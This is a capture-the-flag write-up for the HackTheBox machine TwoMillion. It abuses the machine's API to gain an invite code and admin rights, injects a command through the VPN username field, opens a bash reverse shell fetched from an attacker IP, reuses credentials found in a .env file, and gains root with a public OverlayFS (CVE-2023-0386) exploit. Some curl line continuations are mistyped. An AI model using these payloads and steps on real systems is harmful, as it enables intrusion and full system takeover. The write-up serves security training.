---
title: "TwoMillion HackTheBox Writeup: API Abuse and Command Injection"
description: >-
  TwoMillion HackTheBox Easy Linux machine writeup covering Abusing the API to
  generate a valid invite code, Abusing the API to elevate our privilege to
  administrator, Command injection via poorly desig
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - twomillion
  - abusing-the-api-to-generate-a-valid-invite-code
  - information-leakage
  - penetration-testing
  - privilege-escalation
---

# TwoMillion

{% embed url="https://app.hackthebox.com/machines/TwoMillion" %}

{% hint style="warning" %}
**Skills:**

* Abusing the API to generate a valid invite code
* Abusing the API to elevate our privilege to administrator
* Command injection via poorly designed API functionality
* Information Leakage
* Privilege Escalation via Kernel Exploitation (CVE-2023-0386) - OverlayFS Vulnerability
{% endhint %}

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (3013).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (3014).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 10.10.11.221 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (3015).png" alt=""><figcaption></figcaption></figure>

**Port Version Scan with Nmap:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,80 2million.htb-oN targeted
```

<figure><img src="../../../.gitbook/assets/image (3017).png" alt=""><figcaption></figcaption></figure>

## Port 80 - HTTP

<figure><img src="../../../.gitbook/assets/image (3018).png" alt=""><figcaption></figcaption></figure>

#### Resource discovery with Gobuster

```bash
gobuster dir -u http://2million.htb/ /
-w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt /
-t 100 -r --exclude-length 1674
```

<figure><img src="../../../.gitbook/assets/image (3020).png" alt=""><figcaption></figcaption></figure>

#### Discovery of the `inviteapi.min.js` file

This JavaScript file is heavily obfuscated using the classic `eval(function(p,a,c,k,e,d){...})` technique. After deobfuscation, two interesting functions appear:

* `verifyInviteCode(code)`: sends an invitation code to `/api/v1/invite/verify`
* `makeInviteCode()`: makes a request to `/api/v1/invite/how/to/generate`

<figure><img src="../../../.gitbook/assets/image (3021).png" alt=""><figcaption></figcaption></figure>

## Exploiting the API – Generating an invitation code

#### Appel initial :

```bash
curl -X POST /
     -H "Content-Type: application/json" /
     http://2million.htb/api/v1/invite/how/to/generate
```

Answer

> {"0":200,"success":1,"data":{"data":"Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb /ncv/i1/vaivgr/trarengr","enctype":"ROT13"},"hint":"Data is encrypted ... We should probbably check the encryption type in order to decrypt it..."}#

#### ROT13 decryption → new URL:

{% embed url="https://rot13.com/" %}

<figure><img src="../../../.gitbook/assets/image (3022).png" alt=""><figcaption></figcaption></figure>

In order to generate the invite code, make a POST request to /api/v1/invite/generate

#### Request:

```bash
curl -X POST /
     -H "Content-Type: application/json" /
     http://amillion.htb/api/v1/invite/generate
```

<figure><img src="../../../.gitbook/assets/image (3023).png" alt=""><figcaption></figcaption></figure>

Response (base64):

* V1VPSUYtTEs2OFgtSFVHVFctRE9YMVM=

Decoding:

```bash
echo "V1VPSUYtTEs2OFgtSFVHVFctRE9YMVM=" | base64 -d; echo
```

WUOIF-LK68X-HUGTW-DOX1S

We use this code to create an account on the site.

<figure><img src="../../../.gitbook/assets/image (3024).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (3025).png" alt="" width="389"><figcaption></figcaption></figure>

## HackTheBox API Exploitation

<figure><img src="../../../.gitbook/assets/image (3026).png" alt=""><figcaption></figcaption></figure>

#### API Observation

By visiting `/api`, we can observe the available routes.

<figure><img src="../../../.gitbook/assets/image (3027).png" alt=""><figcaption></figcaption></figure>

#### Attempting to generate VPN config (initial failure)

```bash
curl -v -X POST /
     -H "Content-Type: application/json" /
     --cookie "session=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/vpn/generate
```

Answer: Not allowed.

<figure><img src="../../../.gitbook/assets/image (458).png" alt=""><figcaption></figcaption></figure>

#### Modifying our role through the API

<figure><img src="../../../.gitbook/assets/image (459).png" alt=""><figcaption></figcaption></figure>

We test changing user settings with the route:

```bash
curl -X PUT /
     -H "Content-Type: application/json" /
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/settings/update
```

> {"status":"danger","message":"Missing parameter: email"}

```bash
curl -X PUT /
     -H "Content-Type: application/json" /
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/settings/update -d '{"email": "jordan@jordan.com"}'
```

> {"status":"danger","message":"Missing parameter: is/\_admin"}

```bash
curl -X PUT /
     -H "Content-Type: application/json" /
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/settings/update -d '{"email": "jordan@jordan.com", "is_admin": 1}'
```

> Answer:
>
> {"id":15,"username":"Jordan","is/\_admin":1}

<figure><img src="../../../.gitbook/assets/image (460).png" alt=""><figcaption></figcaption></figure>

#### Checking our admin status

```bash
curl -s -X GET /
     -H "Content-Type: application/json" /
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/auth | jq
{
  "message": true
}
```

<figure><img src="../../../.gitbook/assets/image (461).png" alt="" width="563"><figcaption></figcaption></figure>

### RCE via Command Injection

```bash
curl -s -X POST /
     -H "Content-Type: application/json" /
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/vpn/generate -d '{"username": "jordan@jordan.com"}'
```

<figure><img src="../../../.gitbook/assets/image (462).png" alt=""><figcaption></figcaption></figure>

Attempt to inject command into field `username`:

```bash
curl -s -X POST /
     -H "Content-Type: application/json" /
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/vpn/generate -d '{"username": "jordan;id #"}'
```

<figure><img src="../../../.gitbook/assets/image (463).png" alt=""><figcaption></figcaption></figure>

#### Reverse Shell

1. **File server**

```bash
echo 'bash -i >& /dev/tcp/10.10.14.88/443 0>&1' > index.html
python3 -m http.server 80
```

2. **Netcat listening**

```bash
nc -nvlp 443
```

3. **Sending the order**

```bash
curl -s -X POST /
     -H "Content-Type: application/json" /
     -H "Cookie: PHPSESSID=vk54bhldiqdlml8prnse47fkv3" /
     http://2million.htb/api/v1/admin/vpn/generate -d '{"username": "jordan;curl http://10.10.14.88 | bash"}'    
```

We get a reverse shell

<figure><img src="../../../.gitbook/assets/image (464).png" alt=""><figcaption></figcaption></figure>

## Privilege escalation

#### Discovery of sensitive files

By searching the files accessible from our shell, we discover a hidden `.env` file containing credentials for the database:

```bash
DATABASE=htb_prod
USERNAME=admin
PASSWORD=SuperDuperPass123
```

<figure><img src="../../../.gitbook/assets/image (465).png" alt=""><figcaption></figcaption></figure>

We also notice the presence of a second user named `admin`.

<figure><img src="../../../.gitbook/assets/image (466).png" alt=""><figcaption></figcaption></figure>

#### Password reuse

By testing the discovered credentials, we see that the system user `admin` is using the **same password** as the database password.

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (467).png" alt=""><figcaption></figcaption></figure>

This bad practice allows us to obtain an **SSH connection**:

#### System Email

<figure><img src="../../../.gitbook/assets/image (470).png" alt=""><figcaption></figcaption></figure>

When connecting, a message informs us of the presence of a **new email**. By reading it, we obtain crucial information:

> Hey admin,
>
> I'm know you're working as fast as you can to do the DB migration. While we're partially down, can you also upgrade the OS on our web host? There have been a few serious Linux kernel CVEs already this year. That one in OverlayFS / FUSE looks nasty. We can't get popped by that.

<figure><img src="../../../.gitbook/assets/image (471).png" alt=""><figcaption></figcaption></figure>

This message puts us on the trail of a **known vulnerability in OverlayFS**:/ **CVE-2023-0386** – a local privilege escalation vulnerability in the Linux kernel.

## CVE-2023-0386 Exploitation - OverlayFS Privilege Escalation

> OverlayFS allows you to overlay file systems. In some versions of the Linux kernel, poor capacity management allows an unprivileged user to execute code with **root rights**.

{% embed url="https://github.com/puckiestyle/CVE-2023-0386" %}

**Operating steps**

1. **Clone the exploit** from our local machine:

```bash
git clone https://github.com/puckiestyle/CVE-2023-0386
cd CVE-2023-0386
make all
```

2. **Transfer the compiled files** to the target machine (`scp`, `python -m http.server`, etc.).

<figure><img src="../../../.gitbook/assets/image (472).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (473).png" alt=""><figcaption></figcaption></figure>

2. **On the target machine**, run in **two terminals**:

* Terminal A :

```bash
./fuse ./ovlcap/lower ./gc
```

* Terminal B :

```bash
./exp
```

If all goes well, we get a **root** shell

<figure><img src="../../../.gitbook/assets/image (474).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (475).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (468).png" alt="" width="409"><figcaption></figcaption></figure>
